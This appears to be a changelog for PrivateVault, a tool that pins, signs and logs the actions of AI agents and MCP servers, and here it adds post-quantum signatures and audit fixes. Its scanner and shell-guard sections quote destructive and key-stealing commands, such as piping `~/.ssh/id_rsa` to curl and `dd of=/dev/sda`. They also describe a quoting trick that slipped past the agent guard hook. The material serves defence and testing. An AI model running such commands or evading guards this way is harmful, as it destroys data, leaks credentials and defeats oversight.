  `--min-age DAYS` refuses versions too new; an unreachable log fails
  closed unless `--no-log`.
  `::test_pin_refuses_bytes_the_log_did_not_record`,
  `::test_pin_never_asks_the_log_about_private_packages`,
  `::test_pin_waits_until_versions_are_old_enough`,
  `::test_pin_refuses_a_wrong_key_and_fails_closed_without_the_log`.

### pv pin: each MCP server runs only from the files it was pinned to (ADR 0060)
- **`pv pin add <name> -- npx -y <package>`** (or `uvx <tool>`) installs the
  server into `~/.privatevault/pins/installs/<name>/<version>/` with install
  scripts off, fingerprints every file, its dependencies included, makes the
  folder read-only and pins it in a list signed Ed25519 + ML-DSA-65 by keys
  pv makes for the machine.
  `tests/test_mcp_pins.py::test_pin_npm_installs_read_only_and_starts_only_from_its_files`,
  `::test_pin_uvx_runs_a_console_script_from_its_folder`,
  `::test_pin_install_scripts_stay_off`.
- **`pv wrap --name <name> --pin`** starts it only from those files, with the
  pinned command; a changed file or command is refused and recorded, the
  refusal naming no argument. Given a command after `--`, it pins the server
  the first time it starts.
  `::test_pin_refuses_a_changed_byte_and_a_changed_command`,
  `::test_pin_on_first_use_from_pv_wrap`.
- **`pv pin update <name>`** installs the newest files beside the pinned
  ones, shows the version, the packages changed, added and removed and both
  fingerprints, and switches only on consent. The same package installs to
  the same files, so nothing changed reads as such.
  `::test_pin_update_shows_the_change_and_needs_consent`,
  `::test_pin_installs_are_reproducible`.
- **`pv pin list`, `check`, `remove`**, and `--artifact` for a local server,
  whose folder pv never deletes. `::test_pin_cli_list_check_remove`,
  `::test_pin_local_needs_its_folder_and_never_deletes_it`.

### MCP Control: MCP servers run only as a signed allowlist approves them (ADR 0059)
- **`pv mcp approve`** fingerprints a server's install folder: a SHA-256 over
  every file, folder, link and executable bit, refusing links that lead
  outside it. **`pv mcp sign`** signs the list Ed25519 + ML-DSA-65 with
  AppSec's own keys (`pv mcp keygen`), for 30 days by default.
  `tests/test_mcp_control.py::test_fingerprint_changes_with_any_change`,
  `::test_allowlist_refuses_the_ed25519_half_alone`.
- **`pv wrap --allowlist --trust`** starts the approved command only when the
  list verifies, is in force and the files match. A changed byte, an
  unlisted server, an expired or edited list, a command typed after `--` and
  code-loading variables are refused, and the server never starts.
  `::test_wrap_refuses_a_changed_byte_and_never_starts_it`.
- **Every launch decision is a signed record** in the server's ledger
  (`mcp-launch.<name>`), with the reason, both fingerprints, the list's hash
  and the machine. `::test_wrap_starts_the_approved_server_and_records_it`.
- **`pv mcp report`** writes the client's evidence: the approved catalog,
  every launch, and each ledger whole, checked by the standalone verifier.
  `::test_report_shows_every_launch_and_verifies`.
- **The report cannot be misread.** Each launch names the allowlist it was
  checked against by content hash, so a refusal under an expired or edited
  copy shows as such; `--other-allowlist` names and ships those copies.
  Each ledger says what its records are (launch decisions, tool-call
  decisions, execution records). `launches.csv` gives each launch's full
  record hash and decision ID with the file and line of its record.
  `--show-as REAL=SHOWN` gives a path or machine name a display name on the
  page only; the evidence keeps the real values. Launches are listed by their
  records' own time, finer than the second the page shows, so two servers'
  launches in one second cannot swap.
  `::test_report_names_the_allowlist_each_launch_was_checked_against`,
  `::test_report_display_names_change_the_page_only`,
  `::test_report_orders_launches_by_their_records_time`.
- **`python -m demos.mcp_control`**: the whole story offline in about 15
  seconds. `tests/demos/test_mcp_control_demo.py`.

### Every record post-quantum, and ML-DSA signs in Rust (ADR 0058)
- **ML-DSA-65 signs in Rust** when the `pv_runtime` wheel is installed:
  libcrux-ml-dsa, pinned, with AVX2 or NEON code picked at run time
  (`rust/src/mldsa.rs`). Measured here, a signature takes 201 µs against
  OpenSSL's 1,024 µs. The same seed gives the same key in both, OpenSSL
  checks every signature before it is used, and `PV_MLDSA_BACKEND`
  (`auto`, `rust`, `openssl`) chooses; `GET /` says which signs.
  `tests/test_rust_mldsa_parity.py`, `rust/tests/mldsa.rs`.
- **`PV_HYBRID_RECORDS=1` signs every decision record and execution event
  Ed25519 + ML-DSA-65** (the bound envelope of ADR 0051), so each record is
  post-quantum evidence on its own. `verify_records.py` checks both halves
  of a hybrid record envelope, `--trusted-pq-key-id` pins its ML-DSA key,
  and `--require-hybrid-records` fails any record signed Ed25519 alone;
  `/v1/authorize` and `/v1/verify` check both halves too. Off by default.
  `tests/test_hybrid_records.py`.
- Measured with `tools/bench_record_signing.py` on a two-core machine: a
  hybrid record adds 0.87 ms at the median in Rust, 1.45 ms through
  OpenSSL, and stores 14.4 KB per decision against 2.3 KB.
- The recorder no longer keeps every envelope in memory: past the 4,096
  most recent they are read back from the store. A hybrid envelope is about
  11 KB. `tests/test_hybrid_records.py::test_a_restarted_recorder_loads_no_envelopes_into_memory`.
- **The live demo signs every record hybrid**, and the auditor's check on its
  end screen requires it. **The Claude Code plugin (0.8.0)** accepts a
  hybrid record by its Ed25519 half; `pv up` keeps records Ed25519 until
  installed plugins are 0.8.0. `tests/test_signed_decisions.py::test_hook_accepts_a_record_signed_hybrid`.
- Permits stay Ed25519: one use within 60 seconds, and an ML-DSA signature
  would push the permit header to about 8 KB.

### Real agents leave a log an auditor can check
- **The live refund demo** (`demos/live_checkout`), where a real Claude
  agent works fifteen refund requests, now runs with its decision log signed
  Ed25519 + ML-DSA-65, a checkpoint every second, and two more services: a
  log witness that pins both of the log's keys, and the publisher that
  takes each checkpoint to it (`make up` starts all five; Docker Compose
  too). Before, its API had no decision-signing key at all: records carried
  no envelopes and checkpoints went unsigned.
- At the end of every run the end screen checks the decision log as an
  auditor would: the signed export, the envelopes and the newest witnessed
  checkpoint through `tools/verify_records.py` with both keys and the
  witness pinned, then the same with one byte changed. It measures how
  soon each decision was under a witnessed checkpoint (scripted run here:
  within 1.1 s, median 0.8 s) and the decide round trips the agent saw
  (median 5 ms). Saved with the run, replayed with it; `make audit` runs it
  alone. The opt-in real-model test asserts the same.
- **`pv up`** makes an ML-DSA-65 key beside its Ed25519 one on first run and
  signs a checkpoint every second, so a developer's own Claude Code sessions
  are logged the same way. **`pv verify`** fetches the signed export,
  envelopes and newest checkpoint, runs the standalone verifier with the
  keys pinned and against the checkpoint it verified last, and keeps the
  newest: each run shows the log only grew since the one before.
- Found running it on a Mac: `make up` regenerated a run directory whose
  services were still running. They kept their ports with the old keys,
  answered the new services' health checks, and refused the agent's new key
  (401). Bootstrap now stops a run directory's services before regenerating
  it (checking each pid is still one of them), and `services.sh` refuses to
  start while another process holds a demo port, naming the command that
  finds it. The Anthropic client reads `ANTHROPIC_WORKSPACE_ID` and
  `ANTHROPIC_EXTRA_HEADERS` itself, so the opt-in real-model tests and the
  ablation work with a key that needs a workspace, as `agent.py` did.
- Tests: `tests/demos/test_live_checkout.py` (the check passes, fails on a
  changed byte, every record witnessed within 5 s; replay; a missing
  publisher reported, not waited on; the client's workspace),
  `tests/demos/test_live_checkout_bootstrap.py` (old services stopped, a
  reused pid left alone, a taken port refused), `tests/test_pv_verify.py`
  (keys, checkpoints, pass, growth, a replaced log refused, no verifier, no
  server).

### Export manifests and counterparty acknowledgements are signed hybrid (ADR 0057)
- **The evidence kept longest stayed Ed25519.** Checkpoints and witness
  cosignatures carried a bound Ed25519 + ML-DSA-65 signature; export
  manifests (this file is the one exported, when, for whom) and
  counterparty acknowledgements (I hold checkpoint X) did not, though a
  forger with a future quantum computer could make either then and date it
  now. Export manifests also had no producer outside tests and no
  standalone check.
- `agent_dna.pq_signing.sign_evidence` signs all four: bound hybrid when the
  signer holds an ML-DSA key, else Ed25519. `agent_dna.checkpoint.envelope_problem`
  checks any of them under the rules of ADRs 0050 and 0051; a pinned ML-DSA
  key refuses one stripped back to Ed25519.
- `GET /v1/audit/export/signed` (audit or full scope) returns one zip:
  `records.jsonl`, the bytes `GET /v1/audit/export` returns, and
  `manifest.json` with its SHA-256, record count, time and requesting key,
  signed by the service. 503 without a signing key.
- `tools/verify_records.py --manifest` (check 16, CUSTODY) checks the file's
  SHA-256 and record count and the manifest's signature like a checkpoint's,
  `--trusted-pq-key-id` included; `--trusted-key` may come with `--manifest`
  alone. Synced to drp-spec, pin updated.
- `verify_export_manifest(..., trusted_pq_key_ids=...)` reports
  `post_quantum_verified`; `verify_acknowledgement(..., holder_pq_key_ids=...)`
  refuses an Ed25519-only acknowledgement under a pin. Existing Ed25519
  manifests and acknowledgements still verify unpinned.
- Measured: about 1 ms to sign one hybrid (median), 11.4 KB instead of
  about 0.7 KB. Nothing on the decision path changes.
- `tools/verify_records.py` crashed with a traceback and no verdict on JSON
  nested too deep to parse (records, envelopes, a checkpoint); every input
  now fails as invalid.
- Tests: `tests/test_hybrid_evidence.py` (39: both halves, stripped,
  re-paired and tampered signatures, edited manifests, the standalone
  verifier against the library, the route, acknowledgements, nested JSON).

### Every decision under ML-DSA within a second, decision latency unchanged (ADR 0056)
- **Checkpoints re-read the whole log.** Each one exported and re-hashed
  every record: 374 ms at 23,000 records with decisions stalling behind it,
  1.2 to 1.4 s at 100,000. ML-DSA covers a decision only from the next
  checkpoint someone else holds, so the window was the publisher's interval.
  Signing every decision with ML-DSA instead measured +1.4 ms p50, +4 ms
  p99 and five times the storage; rejected.
- `agent_dna/log_tree.py` keeps the RFC 9162 tree as records arrive: a
  trigger queues each insert, one sequencer gives queued records their
  leaves and stores every complete subtree's root. Checkpoints and
  inclusion and consistency proofs come from it at a cost that does not
  grow with the log; they equal what the export-based code produced.
- **A latent PostgreSQL bug, fixed.** Sequence numbers are handed out at
  insert and transactions commit in any order, so a checkpoint could cover
  seq 101 before 100 committed, and the next one, ordering by seq, read as
  a rewrite to witnesses and the verifier. Leaf order is now the
  sequencer's: a late commit takes the next leaf. Exports follow leaf order
  (on SQLite, unchanged). Existing logs are queued once in seq order, so
  earlier checkpoints still verify.
- `PV_CHECKPOINT_EVERY=1` (with `PV_CHECKPOINT_EVERY_RECORDS`, default 1000)
  signs a version 2 checkpoint every second, served at
  `GET /v1/audit/checkpoint/latest`; `agent_dna.publisher --latest` takes
  each to witnesses once. Failing rounds are retried and shown in
  `GET /v1/runtime`; a malformed value refuses to start.
- SQLite indexes `records(record_hash)` as PostgreSQL does; the sequencer
  holds SQLite's write lock for its writes alone (~1.4 ms a round).
- `tools/latency_guard.py` and CI job `latency`: decisions on a
  100,000-record log with and without one-second checkpoints, interleaved;
  over budget fails. Measured: p50 ~2.0 ms either way, p99 within noise
  (6.7 to 7.5 ms). `tools/prove.py` records a 20,000-record run.
- Tests: `tests/test_log_tree.py` (hash, statement and read counts that do
  not grow with the log; proofs against the full-list ones; the late-commit
  case on PostgreSQL; upgrade of an existing log; concurrent sequencers) and
  `tests/test_checkpointer.py`.
- **Amended 2026-12-09: the guard keeps its log in RAM.**
  `tools/latency_guard.py` puts its 100,000-record log in `/dev/shm`, so
  CI's `latency` job judges what checkpoints cost decisions (CPU, the GIL,
  SQLite's write lock), not how fast the runner's disk syncs. One runner's
  decisions had reached a p99 of 32 ms with no checkpoints at all and 60 ms
  with them, failing a branch that does not touch the checkpointer. The
  budget is unchanged. `--on-disk` measures on disk; without `/dev/shm`, or
  without room in it, the guard says so and uses disk. The log is deleted
  when the run ends.
  `tests/test_checkpointer.py::test_the_latency_guard_keeps_its_log_in_ram_or_says_why`,
  `::test_the_latency_guard_runs`.

### TLS key exchange is post-quantum on OpenSSL 3.5, and says so (ADR 0055)
- **Traffic recorded today could be decrypted later.** TLS carries amounts,
  payees and permits; its X25519 key exchange falls to a future quantum
  computer. OpenSSL 3.5 and later offer hybrid ML-KEM (X25519MLKEM768,
  FIPS 203) first by default, and every TLS context here is a library
  default, but nothing said which OpenSSL a deployment had.
- `agent_dna/pq_tls.py` reads the unencrypted ClientHello and ServerHello
  for the groups offered and chosen (Python 3.12 cannot report them), and
  runs one TLS 1.3 handshake inside the process at startup. The result is
  in the banner either way, in `GET /` (`post_quantum_tls`, without the
  OpenSSL version) and in `GET /v1/runtime`.
- `PV_REQUIRE_PQ_TLS=1` refuses to start the API or the receiver gate unless
  that handshake negotiates ML-KEM; a value other than 0 or 1 refuses too.
- `tools/check_pq_tls.py host[:port] ...` reports what an endpoint chooses
  (an ingress, a load balancer, OPA, an upstream, a receiver gate); exit 1
  with `--require` on a classical choice, 2 when it cannot tell. Standard
  library only.
- Both Python images run the check at build time, so a base on OpenSSL 3.0
  stops the build; CI starts the image with `PV_REQUIRE_PQ_TLS=1` and
  requires `GET /` to name X25519MLKEM768.
- Tests: `tests/test_pq_tls.py` reads real OpenSSL 3.5.9 and 3.0.13
  transcripts (`tests/pq_tls_handshakes.json`), handcrafted TLS 1.2, hello
  retry, alerts and malformed records, runs the self-test and the tool
  against loopback servers (classical-only, not TLS, silent, refused), and
  the startup refusals. Run on OpenSSL 3.0.13 and 3.5.9.

### An independently witnessed log, with proofs for one decision (ADR 0054)
- **Merkle checkpoints.** `pv-checkpoint/2` (`?version=2`) adds the log's
  `origin` and the RFC 9162 Merkle root of the record hashes, keeping every
  version 1 field. `GET /v1/audit/proof/inclusion` and
  `/v1/audit/proof/consistency` serve log2(n)-hash proofs
  (`agent_dna/merkle.py`; every proof up to 33 leaves verifies and every
  one-hash forgery fails, `tests/test_merkle.py`).
- **Witnesses** (`agent_dna/witness.py`): pin a log's keys, hold its newest
  tree, and countersign only a checkpoint that extends it (consistency
  proof), never one that goes backwards or forks.
- **Publisher** (`agent_dna/publisher.py`): fetches, checks the log's
  signature, collects countersignatures, and writes each bundle once to a
  create-only directory or an S3 bucket with Object Lock and a conditional
  write. A witness shortfall is reported; the bundle is still written.
- **Verifiers**: `verify_records.py` checks the Merkle root and, with
  `--witness-key` and `--min-witnesses`, the countersignatures;
  `tools/verify_inclusion.py` proves one decision against a witnessed
  checkpoint without the export. Both pinned to the drp-spec copies.
- Tests: `tests/test_witnessed_log.py` runs the API, two witnesses and the
  publisher end to end, and the operator's attacks with every log key:
  rewrite, fork, roll back, strip, drop a witness, edit a countersignature,
  alter the decision shown.
- `examples/witnessed_log_demo.py` tells the same story with assertions and
  prints the two verifier commands, run as pasted by
  `tests/test_witnessed_log_demo.py`.

### The ML-DSA key can sign without its seed in the API process (ADR 0053)
- `PV_RECEIPT_PQ_SIGNING_KEY` takes `unix:/path/to.sock` (a separate signer
  process, `python -m agent_dna.pq_custody serve`) or `awskms:<key>` (an AWS
  KMS `ML_DSA_65` key) as well as a 64-hex seed. Neither returns the seed.
  The signer process refuses a seed file others can read, listens owner-only,
  signs only bound messages naming its own key (optionally one Ed25519 key
  too), and has no request that exports the key.
- Every custody signature is verified before use; an unreachable or wrong
  signer fails the checkpoint rather than signing Ed25519-only. `gcpkms:` is
  refused for ML-DSA.
- The AWS adapter is tested with botocore's Stubber against the KMS API
  model. Tests: `tests/test_pq_custody.py`.

### Checkpoint holders check the post-quantum half (ADR 0052)
- **The counterparty ledger checked only Ed25519.** A checkpoint stripped of
  its ML-DSA half, or co-signed by any ML-DSA key, was accepted.
  `CounterpartyLedger(..., trusted_pq_key_ids=...)` now requires a hybrid
  signature by a pinned key. Without pins the ledger learns the key from the
  first bound checkpoint it holds and then refuses an Ed25519-only
  checkpoint or another ML-DSA key; a new key is refused until pinned. A
  parallel checkpoint teaches nothing. Learned keys survive a restart.
- Accepting a checkpoint that is already held returns the held copy, not
  the caller's, whose signature the checkpoint hash does not cover.
- Tests: `tests/multi_agent_security/test_counterparty_pq.py`.

### Hybrid signatures are bound: neither half can be stripped or re-paired (ADR 0051)
- **The two halves of a hybrid checkpoint signature were separable.** Each
  signed the bare checkpoint hash, so dropping the ML-DSA half left a valid
  plain Ed25519 signature, and any ML-DSA key that signed the same hash could
  sit beside the honest Ed25519 half. Only a pinned ML-DSA key caught either.
  Both halves now sign one message, `"pv-hybrid-envelope/2" 0x00 || hash ||
  Ed25519 key || ML-DSA key id`, so a stripped or re-paired signature fails
  for every verifier, pinned or not. ML-DSA signs it with an empty context,
  which a KMS or HSM key can produce.
- Envelopes carry `"binding": "pv-hybrid-envelope/2"`; checkpoints signed
  before it verify under ADR 0050's rule. Without a pinned ML-DSA key the
  verifier now verifies both halves of a bound signature and says the key is
  NOT PINNED.
- `spec/test-vectors/hybrid/`: a fixed export and a checkpoint for each way a
  verifier must accept or refuse a hybrid signature, with
  `tools/check_hybrid_vectors.py` to run any verifier over them
  (`tests/test_hybrid_vectors.py`). The demo gains a seventh check: a forger
  holding the Ed25519 key passes when the ML-DSA key is not pinned.

### Checkpoints can carry a hybrid post-quantum signature (ADR 0050)
- **Ed25519 alone would not survive a quantum computer.** With
  `PV_RECEIPT_PQ_SIGNING_KEY` set (a 64-hex ML-DSA seed from
  `python -m agent_dna.pq_signing keygen`), `GET /v1/audit/checkpoint` and
  `python -m agent_dna.checkpoint` sign checkpoints with Ed25519 AND
  ML-DSA-65 (FIPS 204) over the same hash, under the context string
  `pv-hybrid-envelope/1`. A checkpoint commits to every earlier record
  through SHA-256, so the history it covers keeps its proof of origin even
  if Ed25519 falls. Off by default; record envelopes and the decide and
  authorize paths are unchanged.
- `tools/verify_records.py --trusted-pq-key-id` pins the ML-DSA key: the
  checkpoint must then be hybrid and both halves must verify, so stripping
  the post-quantum half fails. Without it the verifier says the ML-DSA half
  was not verified. `GET /` reports the key id to pin.
- Fail closed: KMS references for the ML-DSA key, a seed equal to the
  Ed25519 seed, a build without ML-DSA and the Rust signer are refused.
  An ML-DSA key with no Ed25519 key signs nothing: `python -m
  agent_dna.checkpoint` refuses, and the runtime starts unsigned and says
  the key is unused.
- Uses ML-DSA from pyca/cryptography 50 (already locked); no new dependency.
  Pinned by `tests/test_pq_checkpoint_signatures.py`.
- `examples/post_quantum_checkpoint_demo.py` records an honest, hybrid-signed
  log and a log forged with the Ed25519 key (what Shor's algorithm would
  recover), then runs the independent verifier six ways: Ed25519 alone
  accepts the forgery, and every forgery fails once the ML-DSA key is
  pinned. It prints the re-run commands with real values.
  `tests/test_post_quantum_checkpoint_demo.py` runs it, and runs those
  commands as pasted under sh and zsh.

### pvscan judges a command by its most dangerous part (audit, third batch)
- **Destructive commands were reported as read-only.** The scanner labelled
  `find / -delete`, `rm -r -f / && ls`, `cat ~/.ssh/id_rsa | curl -T - url`
  and `ls; dd of=/dev/sda` "reads only", because a reader's name appeared
  somewhere in each. A command is now split at `;`, `&&`, `||`, `|` and
  newlines; each part is judged on its own, a part no rule recognises is
  UNKNOWN, read-only needs a reader as the part's leading command, and the
  command takes the effect of its most dangerous part. New rules cover any
  `rm`, `find -delete`, `dd of=`, disk-wiping tools, `truncate`, `curl`
  uploads and form posts, `wget` posts, `nc`, `scp` and `rsync` as
  irreversible, and `tee`, `sed -i`, `ln` and redirection to a file as
  changes.
- The two standalone pvscan files are rebuilt from the package, and
  `tests/test_scan_command_effects.py` runs every case against all three
  copies and fails when the standalone files are not the current build. The
  build header now says `+changes` when the bundled sources differ from the
  commit it names.

### Shell commands are judged by what they name and write (audit, second batch)
Each finding was reproduced end to end before it was fixed: against the old
hook, guard and policy, all 13 new red-team cases went through unasked.
- **Quoting no longer hides PrivateVault's state (edge H1).** The hook found
  protected paths by substring, so `cat p > ~/.private''vault/policy.json`
  overwrote the policy. The API now zones every path a command names from
  the parsed command (`evidence.shell.path_zones`), with quoting, escaping and
  assigned variables resolved; naming PrivateVault's state is blocked and
  naming Claude Code or git configuration asks. The hook's own scan also
  reads the command with quotes and backslashes removed.
- **Shell writes outside the project ask, as the Write tool does (edge H2).**
  Only redirections counted as writes. `tee`, `cp`, `mv`, `install`, `ln`,
  `dd of=`, `sort -o`, `uniq`'s output, `find -fprint*` and `-delete`, `rm`,
  `touch`, `truncate`, `chmod`, `sed -i`, `curl -o`, `wget -O` and `tar` now
  report their targets, and `evidence.shell.write_zones` judges each one: a
  write outside the project, to credentials, or to a target only the running
  shell can resolve asks.
- **git that names a URL is network (edge M1).** `git push https://...`,
  `git clone`, `fetch` or `pull` with an address, and `git remote add` or
  `set-url` with one, now meet the network rule; `git push origin main`
  stays quiet.

### Security fixes from the November 2026 audit (first batch)
Each finding was reproduced against master before it was fixed, and each
fix ships with a test that fails on the old code.
- **The policy layer could fail open.** A Rego result of
  `{"outcome": "block"}` without `"fired"` was skipped, so the policy's
  block was lost. A missing `"fired"` now follows the outcome, and an
  unknown or self-contradictory verdict fails closed. The OPA cache, which
  holds only no-objection results, now keys on the full SHA-256 instead of
  64 bits, which a chosen collision could have reused.
- **Release signing trusted the tagged commit's own signer list.** A tag
  on an unmerged branch that added its own key got a signed, published
  release. The tagged commit must now be on master and the signer list is
  read from master; dry runs only run from master; signatures are verified
  against `refs/tags/<tag>`, never a pattern; no step interpolates a value
  into its script.
- **The policy-gate template passed without checking anything** when its
  shallow checkout could not diff against the base branch. It now fetches
  full history and fails when the changed rules cannot be listed.
- **The gateway's listeners acted for any web page.** The MCP proxy and
  HTTPS egress refuse a foreign Host (DNS rebinding), any Origin (cross-site
  requests), an oversized body and, on `/mcp`, a non-JSON body. Deployments
  reached through another name list it in `PV_GATEWAY_ALLOWED_HOSTS`.
- **coding-eval could install code from whoever registers a name on PyPI.**
  It pinned `privatevault-agent-dna==0.3.0`, a name not on PyPI and a
  version never tagged; it now depends on this repository by URL and
  commit, and a test refuses any bare `privatevault-*` pin.

### The receiver ledger runs on PostgreSQL (ADR 0049, step 1)
- `ReceiverLedger` accepts a PostgreSQL URL as well as a file path. Receiver
  hosts on one database share the permit, decision, approval and
  business-key claims and one receipt chain; `pg_compat`'s transaction
  advisory lock is the single writer that SQLite's file lock is today. A
  replayed permit is now detected with `ON CONFLICT DO NOTHING` instead of a
  caught error: PostgreSQL aborts a transaction on any failed statement, so
  the refusal receipt would otherwise have been written in a second
  transaction, outside the lock.
- `tests/receiver/test_receiver_ledger_shared.py`: the PostgreSQL ledger
  matches SQLite operation for operation, and two instances with separate
  connection pools admit one permit, decision, approval and business key
  exactly once under 8 to 16 simultaneous attempts, with one unforked
  receipt chain. A failed receipt leaves no claim behind.
- The receiver kit refuses a database URL in `PV_LEDGER_PATH` instead of
  reading it as a file name, without echoing the URL. Configuring a shared
  ledger, with the synchronous-replication check it requires, is step 2.

### Conformance vectors for the permit-to-wire path
- `spec/execution-v01/vectors/execution-v01.json`: 42 cases another
  implementation can be held to: 21 execution-authorization cases (bytes,
  peer, action, dispatch, request, validity window, single use, signature,
  key usage, trust bundle, schema), 6 receiver-gate presenter cases, 10
  dispatch-witness cases (including a witness that is not independent of
  the permit signer) and 5 authorize-time wire-binding cases. Each case
  declares its intended outcome in `tools/gen_execution_vectors.py`, which
  refuses to write the file if PrivateVault's verifiers disagree;
  `tests/test_execution_vectors.py` replays the committed file and fails when
  it is stale.
- `tools/check_execution_vectors.py`: a second implementation of those
  checks, standard library only, that agrees with every case. Its Ed25519
  matches RFC 8032's Test 1 and libsodium
  (`tests/test_execution_vectors_independent.py`).

### The delegation cap counts delegations (ADR 0048)
- A chain may be a root and up to eight delegations below it, nine links, as
  AAT -02 counts depth. The cap counted links, so a root could carry the
  format's largest limit, `max_depth` 8, yet only seven delegations would
  verify, and the nine-token chain AAT admits at that limit was refused
  (constraint-comparison CC-1). Version 1 chains, which carry no limit, gain
  one hop (`tests/multi_agent_security/test_delegation.py`). Vector PV.17 now
  accepts and the new PV.36 refuses ten links: 36 of 36 vectors agree with
  the code, and 33 of 33 with AAT's reference verifier.

### One legal name for the company
- The company is named one way everywhere: Pentaprime Solutions, Inc., a
  Delaware corporation (`LICENSE`, `README.md`, the documentation headers).
  `tests/test_company_name.py` fails on any other form in a tracked file.

### pv-delegation/2 as AAT -02 conformance vectors
- `vectors/aat02/pv-delegation-2.json`: 35 vectors in the layout of the AAT -02
  suite (draft-niyikiza-oauth-attenuating-agent-tokens-02), each chain real
  pv-delegation/2 links with its AAT view (`par_hash`, `del_depth`,
  `del_max_depth`): narrowing, widening, depth, parent hashes, replay,
  signatures and keys, and constrained arguments. Written by
  `tools/gen_aat02_vectors.py`; `tests/test_aat02_vectors.py` replays every
  vector through `within_scope` and fails on any disagreement, and fails if the
  committed suite is not what the generator writes.
- Each scenario AAT can express is also built as AAT -02 tokens and run
  through AAT's reference Section 8 verifier (tenuo-ai/tenuo
  `ietf/vectors/gen_vectors.py`): 32 of 32 agree with the suite's AAT column,
  and 3 have no AAT counterpart. The tokens are in
  `vectors/aat02/aat-analogues.json`, in the AAT suite's layout
  (`tools/check_aat02_analogues.py`, `tests/test_aat02_analogues.py`).
- `docs/AAT02-VECTORS.md` records two differences from AAT -02: the limit a
  link carries counts delegations as AAT does, but the eight-link cap refuses
  the nine-token chain AAT admits at a limit of 8 (CC-1); and an argument no
  constraint names is free, as in asor (CC-3).

### A decide that fails partway gives back what it claimed (ADR 0047)
- A fault between the engine and the seal kept the grant spend, the
  transaction reservation, the daily limit claim and the chain's budget
  charge: one failing store could block the honest retry of a refund until
  its reservation lapsed. One function, `_release_claims`, now gives them
  back on every path where a decide does not end sealed ALLOW, and the decide
  still fails closed (`tests/test_decide_fault_releases_claims.py`).

### privatevault-gate: no known vulnerabilities
- `zod` 3 to 4.6.7 (memory exhaustion while validating oversized
  collections, high) and a fixed `body-parser` under the MCP SDK (denial of
  service, high). `npm audit` now reports nothing at any severity. The SDK
  supports zod 4; the one schema that changed is the arguments record. The
  gate's suites (`npm test`) and its contract test against a live engine
  (`npm run test:contract`) pass.

### Generated pages are claim sites
- `architecture.html`, `scenarios.html` and `meeting-dashboard.html` were
  regenerated (they still said 1,175 tests) and are now guarded like the
  README: their test count may not overstate the suite or fall more than 40
  behind it (`tests/test_claim_counts.py`).
- Test ids no longer spell out the fake credentials the shell-guard tests
  use, and no generated page may carry a credential-shaped string, fake or
  not (`tests/test_generated_pages_carry_no_credentials.py`): GitHub push
  protection refused a regenerated dashboard that listed one.

### Invariants, onboarding, and documentation that matches the code
- `INVARIANTS.md`: nine promises PrivateVault keeps whatever model drives the
  agent, each naming the tests that enforce it. `tests/test_invariants_doc.py`
  fails if a named test disappears or the list grows past ten.
- The record verifier is now also run with site-packages off, from outside the
  repository, against the committed vectors
  (`tests/test_verifier_runs_on_stdlib.py`), beside the existing static check
  that it imports nothing from this code (`tests/test_verifier_independence.py`).
- `docs/ONBOARDING.md`: setup, reading order, the trusted core, how to make a
  change, how we work with AI assistants, and a glossary
  (`tests/test_docs_structure.py`).
- The decide flow in `ARCHITECTURE.md` and `docs/architecture/FLOWS.md` shows
  the server-side controls of ADRs 0041 to 0046 in their real order
  (`tests/test_architecture_doc.py`, `tests/test_docs_structure.py`).
- `CONTRIBUTING.md` lists exactly the CI gates, and
  `tests/test_contributing_gates.py` keeps the two equal; it also states how
  AI assistants are used here. `AGENTS.md` and the pull request template point
  at the invariants.
- Stale claims corrected: 16 adversarial scenarios, not 11; delegation is built
  (ADR 0042); the composed-line demo uses the contract's level numbers and no
  longer calls records admissible evidence
  (`tests/test_demo_precedence_integrity.py`). The brief that commissioned the
  architecture map moved to `docs/process/architecture-map-brief.md`.

### A refused decide gives back its grant spend (ADR 0046)
- The engine charged a grant as soon as it reached ALLOW. When a later
  control refused the decide (the fact check of ADR 0045, the reservation of
  ADR 0041, the daily limits of ADR 0043, the chain's budgets of ADR 0042),
  the charge stayed: lies were refused but still spent the agent's budget.
  Twelve challenged actions leaked Rs 2,27,415, and a three-minute run spent
  the Rs 10,00,000 grant after about forty honest refunds. Found by the
  continuous challenger's budget oracle (#254).
- `_seal_decision` now gives the spend back with the other claims; only a
  sealed ALLOW keeps it (`tests/demos/test_live_checkout_grant_spend.py`,
  `tests/test_grant_spend_release.py`, `tests/test_pg_grants.py`). The
  challenger's budget check is now a permanent test, no longer an expected
  failure (`tests/demos/test_challenger.py`), and the scheduled run no
  longer accepts it as known.

### Test services no longer collide on a port
- The demo test harnesses picked each service's port one at a time, which can
  hand back the same port twice (7 in 20,000 triples here). The faster
  service then took the slower one's port: in CI the receiver gate answered
  403 on PrivateVault's `/ready` and the attack corpus did not start (PR #251).
  `demos/live_checkout/attacks.py`, `tests/demos/test_live_checkout.py`,
  `tests/demos/test_treasury.py` and `tests/multi_instance/cluster.py` now hold
  every port open until the last is chosen (0 in 20,000).

### PostgreSQL unavailable is answered 503, not a dropped connection
- During a database outage a decide waited for a pooled connection, then
  `psycopg_pool.PoolTimeout` escaped unhandled to uvicorn's last-resort 500,
  which closes the connection; under load that close raced the client's next
  request and surfaced as "connection reset by peer" instead of an answer.
  This was the intermittent failure of
  `tests/multi_instance/test_two_processes.py::test_database_outage_fails_closed_and_recovers`
  (ci #848, PR #251; line 179, during the outage). Reproduced 5 times in 10
  under CPU load.
- `psycopg.OperationalError` and `PoolTimeout` are now answered `503`
  `STORE_UNAVAILABLE` with `Retry-After: 2`; nothing is decided. SQLite errors
  are not mapped (they are more often bugs). Under the same load: 10 of 10
  passed; with the handler removed, 3 of 5 failed.
  `tests/test_decide_reservation.py::test_store_unavailable_is_a_clean_503`.

### ADR 0045: facts are checked against the system of record
- **`PV_FACT_SOURCES`**: a decide that would ALLOW or hold for approval reads
  the order from the system of record (`refund-facts/1`) and is a BLOCK if a
  stated fact differs, is missing or has another type (`FACTS_MISMATCH`), the
  order is unknown, or the source cannot be read (`FACTS_UNAVAILABLE`). The
  facts are verified, not rewritten. `agent_dna/fact_sources.py`,
  `tests/test_fact_sources.py`.
- **Approval drift closed:** a refund made in the payments system while a
  Rs 25,000 approval waited is caught when the approval lands; nothing more is
  paid (was Rs 30,000 on a Rs 25,000 order).
  `tests/demos/test_live_checkout_facts.py::test_refund_during_approval_wait_is_caught`.
- **A tool stating false facts is refused**, e.g. no prior refunds on an
  order that has one, or another customer. `::test_false_facts_are_refused`.
- **Live refund demo:** the mock payments API serves `refund-facts/1`; every
  refund fact is checked. Bootstrap version 4 regenerates older run dirs.
- Documented test count: 3256+.
- Not done: a source that lies or lags is believed; a refund made elsewhere
  between the check and the payment is not seen.

### ADR 0044: configurable receiver clock tolerance
